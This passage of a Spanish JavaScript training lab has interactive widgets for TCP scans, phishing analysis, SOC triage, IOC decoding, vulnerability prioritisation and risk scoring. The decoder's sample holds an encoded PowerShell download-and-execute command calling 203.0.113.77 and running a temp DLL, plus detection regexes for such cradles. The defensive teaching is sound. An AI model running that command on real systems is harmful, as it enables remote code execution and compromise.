/* Laboratorio interactivo: simuladores y utilidades que funcionan 100 % en el navegador.
 * Ningún dato introducido sale del equipo. */
(function () {
  'use strict';
  function h(tag, attrs, hijos) {
    var e = document.createElement(tag);
    if (attrs) for (var k in attrs) {
      if (k === 'class') e.className = attrs[k];
      else if (k === 'html') e.innerHTML = attrs[k];
      else if (k.slice(0, 2) === 'on') e.addEventListener(k.slice(2), attrs[k]);
      else e.setAttribute(k, attrs[k]);
    }
    (hijos || []).forEach(function (c) { if (c != null) e.append(c); });
    return e;
  }
  var esc = function (s) { return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'); };
  var espera = function (ms) { return new Promise(function (r) { setTimeout(r, ms); }); };
  var W = {};

  /* ===================== 1. Saludo TCP y escaneo ===================== */
  W.tcp = function (root) {
    var ESC = {
      abierto: { nombre: 'Conexión a un puerto abierto', puerto: 443, pk: [['c', 'SYN', 'Quiero conectar al 443'], ['s', 'SYN-ACK', 'Puerto abierto: acepto'], ['c', 'ACK', 'Conexión establecida'], ['c', 'PSH-ACK', 'Datos (ClientHello TLS)'], ['s', 'PSH-ACK', 'Respuesta del servidor'], ['c', 'FIN-ACK', 'Cierre ordenado'], ['s', 'FIN-ACK', ''], ['c', 'ACK', '']], nota: 'Saludo completo en tres pasos, intercambio de datos y cierre con FIN. Es el patrón normal de cualquier conexión TCP.' },
      cerrado: { nombre: 'Conexión a un puerto cerrado', puerto: 23, pk: [['c', 'SYN', '¿Telnet?'], ['s', 'RST-ACK', 'Nadie escucha: rechazo']], nota: 'Si no hay ningún servicio escuchando, el sistema responde con RST. Un cortafuegos que descarta en silencio no respondería nada (puerto «filtrado»).' },
      syn: { nombre: 'Escaneo SYN (nmap -sS)', puerto: 22, pk: [['c', 'SYN', 'Sondeo'], ['s', 'SYN-ACK', 'Abierto'], ['c', 'RST', 'El escáner corta sin completar el saludo']], nota: 'El escáner nunca termina el saludo: envía RST tras el SYN-ACK. Muchos saludos a medias hacia muchos puertos son la firma de un escaneo «semiabierto».' },
      barrido: { nombre: 'Barrido de 30 puertos', barrido: true, nota: 'Una misma IP origen toca decenas de puertos en segundos. Suricata o Zeek lo detectan por umbral (p. ej., > 20 puertos distintos en 10 s) y el SIEM puede bloquear la IP automáticamente.' },
    };
    var sel = h('div', { class: 'int-botones' });
    var diag = h('div', { class: 'tcp-diagrama', html: '<div class="tcp-extremo">💻 Cliente<br><code>10.10.0.66</code></div><div class="tcp-filas"></div><div class="tcp-extremo">🖥️ Servidor<br><code>10.10.0.30</code></div>' });
    var filas = diag.querySelector('.tcp-filas');
    var log = h('pre', { class: 'int-log', 'aria-live': 'polite' });
    var nota = h('p', { class: 'int-nota' });
    var corriendo = 0;
    Object.keys(ESC).forEach(function (k) { sel.append(h('button', { class: 'int-btn', onclick: function () { lanzar(k); } }, [ESC[k].nombre])); });
    root.append(sel, diag, h('div', { class: 'int-subtitulo' }, ['📟 Lo que vería tcpdump']), log, nota);
    async function lanzar(k) {
      var id = ++corriendo, e = ESC[k], t0 = 0;
      filas.innerHTML = ''; log.textContent = ''; nota.textContent = '';
      var ts = function () { t0 += 0.000183 + Math.random() * 0.0004; return '10:05:' + (12 + t0).toFixed(6); };
      if (e.barrido) {
        var puertos = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 389, 443, 445, 465, 587, 636, 993, 995, 1433, 1521, 2049, 3306, 3389, 5432, 5900, 5985, 6379, 8080, 8443, 9200];
        var abiertos = { 22: 1, 80: 1, 443: 1 };
        var cont = h('div', { class: 'tcp-contador' }); filas.append(cont);
        for (var i = 0; i < puertos.length; i++) {
          if (id !== corriendo) return;
          var p = puertos[i];
          log.textContent += ts() + ' IP 10.10.0.66.' + (40000 + i) + ' > 10.10.0.30.' + p + ': Flags [S]\n';
          log.textContent += ts() + ' IP 10.10.0.30.' + p + ' > 10.10.0.66.' + (40000 + i) + ': Flags [' + (abiertos[p] ? 'S.' : 'R.') + ']\n';
          log.scrollTop = log.scrollHeight;
          cont.innerHTML = '<b>' + (i + 1) + '</b> puertos sondeados · abiertos: ' + Object.keys(abiertos).filter(function (x) { return puertos.indexOf(+x) <= i; }).join(', ');
          if (i === 20) cont.insertAdjacentHTML('afterend', '<div class="tcp-alerta">🚨 Suricata: <code>ET SCAN Possible Nmap SYN Scan</code> · 10.10.0.66 → 10.10.0.30 · &gt;20 puertos en 10 s</div>');
          await espera(110);
        }
        nota.textContent = e.nota; return;
      }
      for (var j = 0; j < e.pk.length; j++) {
        if (id !== corriendo) return;
        var pk = e.pk[j], c2s = pk[0] === 'c';
        var fila = h('div', { class: 'tcp-fila ' + (c2s ? 'ida' : 'vuelta') + (/RST/.test(pk[1]) ? ' rst' : '') });
        fila.innerHTML = '<div class="tcp-flecha"><span class="tcp-flags">' + pk[1] + '</span><span class="tcp-desc">' + esc(pk[2]) + '</span></div>';
        filas.append(fila);
        var fl = pk[1].replace('SYN-ACK', 'S.').replace('RST-ACK', 'R.').replace('PSH-ACK', 'P.').replace('FIN-ACK', 'F.').replace('SYN', 'S').replace('RST', 'R').replace('ACK', '.');
        log.textContent += ts() + ' IP ' + (c2s ? '10.10.0.66.51514 > 10.10.0.30.' + e.puerto : '10.10.0.30.' + e.puerto + ' > 10.10.0.66.51514') + ': Flags [' + fl + ']' + (/P/.test(fl) ? ', length 517' : '') + '\n';
        await espera(750);
      }
      if (id === corriendo) nota.textContent = e.nota;
    }
    lanzar('abierto');
  };

  /* ===================== 2. Defensa en profundidad ===================== */
  W.queso = function (root) {
    var CAPAS = [
      { id: 'correo', nombre: 'Filtrado de correo y concienciación', fase: 'Phishing', p: 0.6, icono: '📧' },
      { id: 'mfa', nombre: 'MFA resistente a phishing', fase: 'Uso de credenciales', p: 0.85, icono: '🔑' },
      { id: 'edr', nombre: 'EDR en modo bloqueo', fase: 'Ejecución de malware', p: 0.7, icono: '🛡️' },
      { id: 'seg', nombre: 'Segmentación y tiering', fase: 'Movimiento lateral', p: 0.55, icono: '🧱' },
      { id: 'copias', nombre: 'Copias inmutables probadas', fase: 'Impacto (cifrado)', p: 0.9, icono: '💾' },
    ];
    var activas = { correo: true, mfa: false, edr: true, seg: false, copias: false };
    var lista = h('div', { class: 'queso-capas' });
    var pista = h('div', { class: 'queso-pista' });
    var res = h('div', { class: 'queso-resultado', 'aria-live': 'polite' });
    CAPAS.forEach(function (c) {
      var lab = h('label', { class: 'queso-capa' });
      var cb = h('input', { type: 'checkbox' }); cb.checked = activas[c.id];
      cb.onchange = function () { activas[c.id] = cb.checked; pintar(); };
      lab.append(cb, h('span', { html: c.icono + ' <b>' + c.nombre + '</b><small>Frena «' + c.fase + '» en el ' + Math.round(c.p * 100) + ' % de los casos</small>' }));
      lista.append(lab);
    });
    function pintar() {
      pista.innerHTML = '<div class="queso-atacante">🦹</div>' + CAPAS.map(function (c) { return '<div class="queso-loncha ' + (activas[c.id] ? 'on' : 'off') + '" title="' + esc(c.nombre) + '"><span>' + c.icono + '</span><small>' + c.fase + '</small></div>'; }).join('') + '<div class="queso-objetivo">🏢</div><div class="queso-bala"></div>';
      var exito = CAPAS.reduce(function (a, c) { return a * (activas[c.id] ? 1 - c.p : 1); }, 1);
      res.innerHTML = 'Probabilidad de que un ataque llegue hasta el final: <b class="' + (exito > 0.2 ? 'mal' : exito > 0.02 ? 'medio' : 'bien') + '">' + (exito * 100).toFixed(exito < 0.01 ? 2 : 1) + ' %</b><br><small>Cada capa es imperfecta, pero al apilarlas las probabilidades se multiplican.</small>';
    }
    async function atacar() {
      var bala = pista.querySelector('.queso-bala'), lonchas = pista.querySelectorAll('.queso-loncha');
      bala.className = 'queso-bala'; bala.style.left = '2%'; bala.style.opacity = 1;
      for (var i = 0; i < CAPAS.length; i++) {
        await espera(80);
        bala.style.left = (12 + i * 16.4) + '%';
        await espera(520);
        if (activas[CAPAS[i].id] && Math.random() < CAPAS[i].p) {
          bala.classList.add('parada'); lonchas[i].classList.add('impacto');
          res.insertAdjacentHTML('beforeend', '<div class="queso-log">🛡️ Ataque detenido en: <b>' + CAPAS[i].nombre + '</b></div>');
          setTimeout(function (l) { l.classList.remove('impacto'); }, 900, lonchas[i]);
          return;
        }
      }
      bala.style.left = '93%'; bala.classList.add('exito');
      res.insertAdjacentHTML('beforeend', '<div class="queso-log mal">💥 El ataque atravesó todas las capas y cifró la empresa.</div>');
    }
    function simular() {
      var n = 1000, paradas = CAPAS.map(function () { return 0; }), ok = 0;
      for (var k = 0; k < n; k++) {
        var parado = false;
        for (var i = 0; i < CAPAS.length && !parado; i++) if (activas[CAPAS[i].id] && Math.random() < CAPAS[i].p) { paradas[i]++; parado = true; }
        if (!parado) ok++;
      }
      res.insertAdjacentHTML('beforeend', '<div class="queso-sim">' + CAPAS.map(function (c, i) { return '<div><span>' + c.icono + ' ' + c.fase + '</span><i style="width:' + (paradas[i] / n * 100) + '%"></i><b>' + paradas[i] + '</b></div>'; }).join('') + '<div class="mal"><span>💥 Éxito del atacante</span><i style="width:' + (ok / n * 100) + '%"></i><b>' + ok + '</b></div><small>Resultado de 1000 ataques simulados.</small></div>');
    }
    root.append(lista, pista, h('div', { class: 'int-botones' }, [h('button', { class: 'int-btn primario', onclick: atacar }, ['🦹 Lanzar un ataque']), h('button', { class: 'int-btn', onclick: simular }, ['🎲 Simular 1000 ataques'])]), res);
    pintar();
  };

  /* ===================== 3. Analizador de phishing ===================== */
  W.phishing = function (root) {
    var PISTAS = {
      nombre: 'El nombre visible dice «Microsoft 365», pero la dirección real es de un dominio ajeno (<code>ms365-notificaciones.com</code>). Mira siempre la dirección, no el nombre.',
      replyto: 'La respuesta iría a otra dirección distinta del remitente (<code>Reply-To</code>), típico del fraude BEC.',
      saludo: 'Saludo genérico: el servicio real conoce tu nombre.',
      urgencia: 'Urgencia y amenaza («en 24 horas», «se eliminarán»): buscan que actúes sin pensar.',
      enlace: 'El texto del botón no dice adónde lleva. Al pasar el ratón se ve <code>https://login-microsoftonline.verify-sso.top/…</code>: un dominio que imita a Microsoft.',
      adjunto: 'Adjunto <code>.htm</code>: abre una página de inicio de sesión falsa en local y evita los filtros de URL.',
      auth: 'Las cabeceras muestran <code>spf=fail</code>, <code>dkim=none</code> y <code>dmarc=fail</code>: el servidor emisor no está autorizado por el dominio.',
    };
    var total = Object.keys(PISTAS).length, encontradas = {};
    var marcador = h('div', { class: 'ph-marcador' });
    var expl = h('div', { class: 'ph-explicaciones', 'aria-live': 'polite' });
    var correo = h('div', { class: 'ph-correo', html:
      '<div class="ph-cab"><div><span class="ph-campo">De:</span> <span class="ph-pista" data-p="nombre">Microsoft 365 &lt;no-reply@ms365-notificaciones.com&gt;</span></div>' +
      '<div><span class="ph-campo">Responder a:</span> <span class="ph-pista" data-p="replyto">soporte.cuentas@proton.me</span></div>' +
      '<div><span class="ph-campo">Para:</span> agarcia@empresa.es</div>' +
      '<div><span class="ph-campo">Asunto:</span> ⚠️ Acción requerida: 3 mensajes retenidos en cuarentena</div></div>' +
      '<div class="ph-cuerpo"><p class="ph-pista" data-p="saludo">Estimado usuario,</p>' +
      '<p>Su buzón tiene <b>3 mensajes entrantes retenidos</b> por la política de seguridad. <span class="ph-pista" data-p="urgencia">Si no los revisa en las próximas 24 horas, se eliminarán de forma permanente.</span></p>' +
      '<p><a href="#" class="ph-boton ph-pista" data-p="enlace" title="https://login-microsoftonline.verify-sso.top/oauth2/?u=agarcia@empresa.es">Revisar mensajes</a></p>' +
      '<p>Gracias,<br>El equipo de Microsoft 365</p>' +
      '<div class="ph-adjunto ph-pista" data-p="adjunto">📎 Mensajes_retenidos.htm <small>(12 KB)</small></div></div>' +
      '<details class="ph-cabeceras"><summary>Ver cabeceras técnicas</summary><pre>Received: from mail.ms365-notificaciones.com (198.51.100.23)\n<span class="ph-pista" data-p="auth">Authentication-Results: mx.empresa.es; spf=fail smtp.mailfrom=ms365-notificaciones.com;\n  dkim=none; dmarc=fail (p=reject) header.from=ms365-notificaciones.com</span>\nReturn-Path: &lt;bounce@ms365-notificaciones.com&gt;\nX-Mailer: PHPMailer 6.9.1</pre></details>' });
    correo.addEventListener('click', function (e) {
      var p = e.target.closest('.ph-pista'); if (!p) return; e.preventDefault();
      var k = p.dataset.p; correo.querySelectorAll('[data-p="' + k + '"]').forEach(function (x) { x.classList.add('encontrada'); });
      if (!encontradas[k]) { encontradas[k] = 1; expl.insertAdjacentHTML('beforeend', '<div class="ph-exp">🔍 ' + PISTAS[k] + '</div>'); }
      pintar();
    });
    function pintar() {
      var n = Object.keys(encontradas).length;
      marcador.innerHTML = 'Pistas encontradas: <b>' + n + ' / ' + total + '</b>' + (n === total ? ' · 🎉 ¡Todas! Ahora, repórtalo con el botón «Reportar phishing».' : '');
    }
    var revelar = h('button', { class: 'int-btn', onclick: function () { correo.querySelector('details').open = true; correo.querySelectorAll('.ph-pista').forEach(function (p) { if (!encontradas[p.dataset.p]) p.click(); }); } }, ['Mostrar todas']);
    root.append(h('p', { class: 'int-nota' }, ['Haz clic en cada elemento sospechoso del correo (incluidas las cabeceras técnicas).']), correo, h('div', { class: 'int-botones' }, [marcador, revelar]), expl);
    pintar();
  };

  /* ===================== 4. Triaje del SOC ===================== */
  W.triaje = function (root) {
    var A = [
      { t: '5 inicios de sesión fallidos (4625) de <b>blopez</b> y después uno correcto, desde su equipo habitual WS02, a las 08:03.', ok: 'fp', exp: 'Patrón típico de alguien que se equivoca al teclear a primera hora: pocos fallos, mismo equipo, éxito final. Se cierra como benigno (y se puede ajustar el umbral).' },
      { t: '<code>WINWORD.EXE</code> lanza <code>powershell.exe -nop -w hidden -enc SQBFAFgA…</code> en WS01 (agarcia).', ok: 'esc', exp: 'Office lanzando PowerShell oculto y codificado es una señal casi inequívoca de macro maliciosa. Se aísla el equipo y se escala como incidente.' },
      { t: 'Inicio de sesión correcto de <b>agarcia</b> desde Madrid a las 10:00 y desde Lagos (Nigeria) a las 10:20, sin VPN corporativa.', ok: 'esc', exp: 'Viaje imposible: 20 minutos entre dos países. Indica robo de sesión o credenciales. Se revocan sesiones y se escala.' },
      { t: 'El escáner de vulnerabilidades <code>VULN01</code> sondea 1.200 puertos de la red de servidores los martes a las 02:00, como cada semana.', ok: 'fp', exp: 'Actividad autorizada y documentada. Se cierra y se crea una exclusión acotada (origen, horario), nunca global.' },
      { t: 'Solicitudes de tique Kerberos (4769) con cifrado RC4 a 37 cuentas de servicio distintas desde WS03 en 2 minutos.', ok: 'esc', exp: 'Kerberoasting: un equipo pidiendo tiques RC4 para muchas cuentas con SPN. Se escala y se revisan las contraseñas de esas cuentas.' },
      { t: 'Un usuario de marketing descarga 40 ficheros de SharePoint en una hora; es su primer día en un proyecto nuevo.', ok: 'inv', exp: 'Puede ser legítimo o una fuga. Falta contexto: se investiga (¿tiene permisos por el proyecto? ¿qué ficheros? ¿destino posterior?) antes de decidir.' },
      { t: 'Regla de buzón nueva en la cuenta de <b>finanzas</b> que mueve a «RSS» los correos que contienen «factura», «pago» o «IBAN».', ok: 'esc', exp: 'Persistencia clásica de BEC: el atacante oculta las respuestas sobre pagos. Se escala como cuenta comprometida.' },
    ];
    var OPC = { fp: '✅ Benigno / falso positivo', inv: '🔎 Investigar más', esc: '🚨 Escalar como incidente' };
    var i = 0, aciertos = 0;
    var caja = h('div', { class: 'tri-caja' });
    function mostrar() {
      if (i >= A.length) {
        caja.innerHTML = '<div class="tri-fin">Turno terminado: <b>' + aciertos + ' / ' + A.length + '</b> decisiones correctas. ' + (aciertos >= 6 ? '🏆 ¡Lista para el nivel 2!' : aciertos >= 4 ? '👍 Buen criterio; repasa los capítulos 25 y 28.' : '📘 Repasa los capítulos 12, 20 y 28.') + '</div>';
        caja.append(h('button', { class: 'int-btn primario', onclick: function () { i = 0; aciertos = 0; mostrar(); } }, ['Repetir el turno']));
        return;
      }
      var a = A[i];
      caja.innerHTML = '<div class="tri-cab">Alerta ' + (i + 1) + ' de ' + A.length + ' · <span>' + '★'.repeat(aciertos) + '</span></div><div class="tri-alerta">🚨 ' + a.t + '</div>';
      var bs = h('div', { class: 'int-botones' });
      Object.keys(OPC).forEach(function (k) {
        bs.append(h('button', { class: 'int-btn', onclick: function () {
          var bien = k === a.ok; if (bien) aciertos++;
          bs.querySelectorAll('button').forEach(function (b) { b.disabled = true; });
          caja.append(h('div', { class: 'tri-fb ' + (bien ? 'bien' : 'mal'), html: (bien ? '✔️ Correcto. ' : '✖️ Mejor: <b>' + OPC[a.ok] + '</b>. ') + a.exp }));
          caja.append(h('button', { class: 'int-btn primario', onclick: function () { i++; mostrar(); } }, [i < A.length - 1 ? 'Siguiente alerta →' : 'Ver resultado']));
        } }, [OPC[k]]));
      });
      caja.append(bs);
    }
    root.append(caja); mostrar();
  };

  /* ===================== 5. Decodificador y extractor de IOC ===================== */
  W.decodificador = function (root) {
    var ta = h('textarea', { class: 'dec-entrada', rows: 4, spellcheck: 'false', 'aria-label': 'Texto a analizar', placeholder: 'Pega aquí un comando, una URL codificada, Base64 o un fragmento de log…' });
    var defang = h('input', { type: 'checkbox' }); defang.checked = true;
    var out = h('div', { class: 'dec-salida', 'aria-live': 'polite' });
    var EJ = 'powershell.exe -nop -w hidden -enc ' + btoa(String.fromCharCode.apply(null, Array.from("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.77/a'); Start-Process rundll32 'C:\\Users\\agarcia\\AppData\\Local\\Temp\\upd.dll,Start' # update-cdn-check.com").reduce(function (a, ch) { a.push(ch.charCodeAt(0) & 255, ch.charCodeAt(0) >> 8); return a; }, [])));
    function b64(s) { try { var bin = atob(s.replace(/\s+/g, '')); return Uint8Array.from(bin, function (c) { return c.charCodeAt(0); }); } catch (e) { return null; } }
    function decodificar(bytes) {
      var nul = 0; for (var i = 1; i < bytes.length; i += 2) if (bytes[i] === 0) nul++;
      var utf16 = bytes.length > 4 && nul > bytes.length / 4;
      try { return { txt: new TextDecoder(utf16 ? 'utf-16le' : 'utf-8', { fatal: false }).decode(bytes), cod: utf16 ? 'UTF-16LE (típico de PowerShell -EncodedCommand)' : 'UTF-8' }; } catch (e) { return null; }
    }
    function iocs(t) {
      var r = { URL: [], IPv4: [], Dominio: [], 'Hash (MD5/SHA1/SHA256)': [], Fichero: [] };
      var add = function (k, v) { if (r[k].indexOf(v) < 0) r[k].push(v); };
      (t.match(/\bhttps?:\/\/[^\s'"<>)]+/gi) || []).forEach(function (u) { add('URL', u); });
      (t.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g) || []).forEach(function (u) { add('IPv4', u); });
      (t.match(/\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+(?:com|net|org|info|top|xyz|io|es|ru|cn|biz|online|site|club|me|co|uk|de|fr|eu|cc|tk|app|dev|cloud|live|shop)\b/gi) || []).forEach(function (u) { if (!/^\d/.test(u) && !/\.(dll|exe|ps1)$/i.test(u)) add('Dominio', u.toLowerCase()); });
      (t.match(/\b(?:[a-f0-9]{64}|[a-f0-9]{40}|[a-f0-9]{32})\b/gi) || []).forEach(function (u) { add('Hash (MD5/SHA1/SHA256)', u.toLowerCase()); });
      (t.match(/[\w\-. ]+\.(?:dll|exe|ps1|vbs|js|hta|bat|lnk|iso|docm|xlsm|scr|msi)\b/gi) || []).forEach(function (u) { var f = u.trim().split(/[\\/ ]/).pop(); if (!/^(powershell|pwsh|cmd|rundll32|regsvr32|mshta|wscript|cscript|explorer|svchost)\.exe$/i.test(f)) add('Fichero', f); });
      return r;
    }
    var df = function (s) { return defang.checked ? s.replace(/^http/i, 'hxxp').replace(/\./g, '[.]') : s; };
    function analizar() {
      var t = ta.value, capas = [], actual = t;
      var html = '';
      for (var n = 0; n < 4; n++) {
        var m = actual.match(/(?:-e(?:nc(?:odedcommand)?)?\s+)?([A-Za-z0-9+/]{24,}={0,2})/);
        if (/%[0-9a-f]{2}/i.test(actual) && n === 0) { try { var u = decodeURIComponent(actual); if (u !== actual) { capas.push({ tipo: 'URL-decode', txt: u }); actual = u; continue; } } catch (e) {} }
        if (!m) break;
        var by = b64(m[1]); if (!by) break;
        var d = decodificar(by); if (!d || /[\x00-\x08\x0e-\x1f]/.test(d.txt.slice(0, 200))) break;
        capas.push({ tipo: 'Base64 → ' + d.cod, txt: d.txt }); actual = d.txt;
      }
      capas.forEach(function (c, i) { html += '<div class="dec-capa"><div class="dec-tipo">Capa ' + (i + 1) + ': ' + c.tipo + '</div><pre>' + esc(c.txt) + '</pre></div>'; });
      if (!capas.length && t.trim()) html += '<div class="int-nota">No se ha encontrado nada codificado; se extraen indicadores del texto tal cual.</div>';
      var todo = [t].concat(capas.map(function (c) { return c.txt; })).join('\n');
      var r = iocs(todo), filas = '';
      Object.keys(r).forEach(function (k) { r[k].forEach(function (v) { filas += '<tr><td>' + k + '</td><td><code>' + esc(df(v)) + '</code></td></tr>'; }); });
      html += '<div class="int-subtitulo">🎯 Indicadores de compromiso</div>' + (filas ? '<table class="int-tabla"><tbody>' + filas + '</tbody></table>' : '<p class="int-nota">Sin indicadores.</p>');
      var sosp = [];
      if (/iex|invoke-expression/i.test(todo)) sosp.push('Ejecuta código descargado en memoria (IEX)');
      if (/downloadstring|downloadfile|invoke-webrequest|net\.webclient|bitsadmin|certutil.*-urlcache/i.test(todo)) sosp.push('Descarga desde Internet');
      if (/-w(?:indowstyle)?\s+hidden/i.test(todo)) sosp.push('Ventana oculta');
      if (/-nop\b|-noprofile/i.test(todo)) sosp.push('Ignora el perfil de PowerShell');
      if (/rundll32|regsvr32|mshta/i.test(todo)) sosp.push('Usa binarios del sistema para ejecutar código (LOLBins, ATT&CK T1218)');
      if (/\\temp\\|appdata/i.test(todo)) sosp.push('Ejecuta desde carpetas temporales del usuario');
      if (sosp.length) html += '<div class="int-subtitulo">⚠️ Comportamientos sospechosos</div><ul class="dec-sosp">' + sosp.map(function (s) { return '<li>' + s + '</li>'; }).join('') + '</ul>';
      out.innerHTML = html;
    }
    ta.addEventListener('input', analizar); defang.onchange = analizar;
    root.append(ta, h('div', { class: 'int-botones' }, [h('button', { class: 'int-btn', onclick: function () { ta.value = EJ; analizar(); } }, ['Cargar el ejemplo de INC-0412']), h('label', { class: 'int-check' }, [defang, ' Neutralizar indicadores (hxxp, [.])'])]), out,
      h('p', { class: 'int-nota' }, ['🔒 Todo se procesa en tu navegador; no se envía nada a Internet. Aun así, no pegues datos sensibles reales.']));
    ta.value = EJ; analizar();
  };

  /* ===================== 6. Priorización de vulnerabilidades ===================== */
  W.vulns = function (root) {
    var V = [
      { id: 'CVE-2024-3400', d: 'PAN-OS GlobalProtect (cortafuegos perimetral)', cvss: 10.0, epss: 0.96, kev: true, internet: true, critico: true },
      { id: 'CVE-2023-4966', d: 'Citrix NetScaler «Citrix Bleed»', cvss: 9.4, epss: 0.94, kev: true, internet: true, critico: true },
      { id: 'CVE-EJEMPLO-01', d: 'Biblioteca de gráficos en una aplicación interna (caso ficticio)', cvss: 9.8, epss: 0.004, kev: false, internet: false, critico: false },
      { id: 'CVE-2024-21412', d: 'Windows SmartScreen (puestos de trabajo)', cvss: 8.1, epss: 0.72, kev: true, internet: false, critico: false },
      { id: 'CVE-2023-48795', d: 'SSH «Terrapin» en servidores Linux internos', cvss: 5.9, epss: 0.6, kev: false, internet: false, critico: true },
      { id: 'CVE-2024-6387', d: 'OpenSSH «regreSSHion» en un bastión expuesto', cvss: 8.1, epss: 0.4, kev: false, internet: true, critico: true },
    ];
    var orden = 'riesgo';
    var tabla = h('div', { class: 'tabla-int' });
    function prioridad(v) {
      if (v.kev && v.internet) return [4, 'Inmediata', '≤ 48 h'];
      if (v.kev || (v.epss >= 0.1 && v.internet)) return [3, 'Alta', '≤ 7 días'];
      if (v.epss >= 0.1 || (v.cvss >= 9 && v.critico) || v.internet) return [2, 'Media', '≤ 30 días'];
      return [1, 'Baja', 'Ciclo normal'];
    }
    function pintar() {
      var arr = V.slice().sort(function (a, b) { return orden === 'cvss' ? b.cvss - a.cvss : (prioridad(b)[0] - prioridad(a)[0]) || (b.epss - a.epss); });
      tabla.innerHTML = '<table class="int-tabla"><thead><tr><th>#</th><th>Vulnerabilidad</th><th>CVSS</th><th>EPSS</th><th>KEV</th><th>Internet</th><th>Activo crítico</th><th>Prioridad</th></tr></thead><tbody>' +
        arr.map(function (v, i) {
          var p = prioridad(v);
          var tog = function (k) { return '<label class="int-check"><input type="checkbox" data-id="' + v.id + '" data-k="' + k + '"' + (v[k] ? ' checked' : '') + '></label>'; };
          return '<tr><td>' + (i + 1) + '</td><td><b>' + v.id + '</b><br><small>' + esc(v.d) + '</small></td><td>' + v.cvss.toFixed(1) + '</td><td>' + (v.epss * 100).toFixed(1) + ' %</td><td>' + tog('kev') + '</td><td>' + tog('internet') + '</td><td>' + tog('critico') + '</td><td><span class="vul-p p' + p[0] + '">' + p[1] + '</span><br><small>' + p[2] + '</small></td></tr>';
        }).join('') + '</tbody></table>';
    }
    tabla.addEventListener('change', function (e) { var c = e.target; if (!c.dataset.id) return; V.forEach(function (v) { if (v.id === c.dataset.id) v[c.dataset.k] = c.checked; }); pintar(); });
    var bR = h('button', { class: 'int-btn primario', onclick: function () { orden = 'riesgo'; bR.classList.add('primario'); bC.classList.remove('primario'); pintar(); } }, ['Ordenar por riesgo real (KEV + EPSS + exposición)']);
    var bC = h('button', { class: 'int-btn', onclick: function () { orden = 'cvss'; bC.classList.add('primario'); bR.classList.remove('primario'); pintar(); } }, ['Ordenar solo por CVSS']);
    root.append(h('div', { class: 'int-botones' }, [bR, bC]), tabla, h('p', { class: 'int-nota', html: 'Compara los dos órdenes: el CVSS 9,8 de una biblioteca interna sin explotación conocida baja al final, mientras que un cortafuegos expuesto con explotación activa (KEV) va primero. Cambia las casillas para ver cómo varía la prioridad. Datos ilustrativos; consulta los valores vigentes en <a href="https://www.first.org/epss/" target="_blank" rel="noopener">FIRST EPSS</a> y el <a href="https://www.cisa.gov/known-exploited-vulnerabilities-catalog" target="_blank" rel="noopener">catálogo KEV</a> (capítulo 32).' }));
    pintar();
  };

  /* ===================== 7. Matriz de riesgo y ALE ===================== */
  W.riesgo = function (root) {
    var PROB = ['Improbable', 'Posible', 'Probable', 'Muy probable'], IMP = ['Bajo', 'Medio', 'Alto', 'Muy alto'];
    var sel = { p: 2, i: 3 };
    var mat = h('div', { class: 'rg-matriz' });
    var info = h('div', { class: 'rg-info', 'aria-live': 'polite' });
    function nivel(p, i) { var s = (p + 1) * (i + 1); return s >= 12 ? ['Crítico', 'critico'] : s >= 8 ? ['Alto', 'alto'] : s >= 4 ? ['Medio', 'medio'] : ['Bajo', 'bajo']; }
    var TRAT = { critico: 'Tratamiento inmediato: mitigar con controles y escalar a la dirección. No es aceptable mantenerlo.', alto: 'Plan de mitigación con plazo y responsable; considerar transferir parte (seguro).', medio: 'Mitigar cuando sea rentable o aceptar formalmente con revisión periódica.', bajo: 'Aceptar y vigilar; revisar si cambia el contexto.' };
    function pintarM() {
      var html = '<div class="rg-eje-y">Probabilidad ↑</div><div class="rg-rejilla">';
      for (var p = 3; p >= 0; p--) { html += '<div class="rg-etq">' + PROB[p] + '</div>'; for (var i = 0; i < 4; i++) { var n = nivel(p, i); html += '<button class="rg-celda ' + n[1] + (sel.p === p && sel.i === i ? ' sel' : '') + '" data-p="' + p + '" data-i="' + i + '" aria-label="' + PROB[p] + ', impacto ' + IMP[i] + '">' + n[0] + '</button>'; } }
      html += '<div></div>' + IMP.map(function (x) { return '<div class="rg-etq abajo">' + x + '</div>'; }).join('') + '</div><div class="rg-eje-x">Impacto →</div>';
      mat.innerHTML = html;
      var n = nivel(sel.p, sel.i);
      info.innerHTML = '<div class="rg-nivel ' + n[1] + '">Riesgo ' + n[0] + '</div><p>' + TRAT[n[1]] + '</p>';
    }
    mat.addEventListener('click', function (e) { var c = e.target.closest('.rg-celda'); if (!c) return; sel = { p: +c.dataset.p, i: +c.dataset.i }; pintarM(); });
    var campos = { valor: 500000, ef: 40, aro: 0.3, aro2: 0.08, coste: 40000 };
    var form = h('div', { class: 'rg-form' });
    var etiquetas = { valor: 'Valor del activo (€)', ef: 'Factor de exposición (%)', aro: 'Ocurrencias al año (ARO) sin control', aro2: 'ARO con el control', coste: 'Coste anual del control (€)' };
    var resul = h('div', { class: 'rg-resultado' });
    Object.keys(campos).forEach(function (k) { var inp = h('input', { type: 'number', step: 'any', value: campos[k] }); inp.oninput = function () { campos[k] = +inp.value || 0; calc(); }; form.append(h('label', null, [etiquetas[k], inp])); });
    var eur = function (x) { return Math.round(x).toLocaleString('es-ES') + ' €'; };
    function calc() {
      var sle = campos.valor * campos.ef / 100, ale = sle * campos.aro, ale2 = sle * campos.aro2, rosi = campos.coste ? (ale - ale2 - campos.coste) / campos.coste : 0;
      resul.innerHTML = '<div><span>SLE = valor × EF</span><b>' + eur(sle) + '</b></div><div><span>ALE sin control</span><b>' + eur(ale) + '</b></div><div><span>ALE con control</span><b>' + eur(ale2) + '</b></div><div class="' + (rosi > 0 ? 'bien' : 'mal') + '"><span>Retorno de la inversión (ROSI)</span><b>' + (rosi * 100).toFixed(0) + ' %</b></div><p class="int-nota">' + (rosi > 0 ? 'El control se paga solo: reduce la pérdida esperada más de lo que cuesta.' : 'Con estos datos, el control cuesta más de lo que ahorra: busca alternativas o reconsidera las estimaciones.') + ' Para estimaciones con incertidumbre, usa rangos y FAIR (capítulo 35).</p>';
    }
    root.append(h('div', { class: 'rg-dos' }, [h('div', null, [mat, info]), h('div', null, [h('div', { class: 'int-subtitulo' }, ['💶 Cuantificar: pérdida anual esperada']), form, resul])]));
    pintarM(); calc();
  };

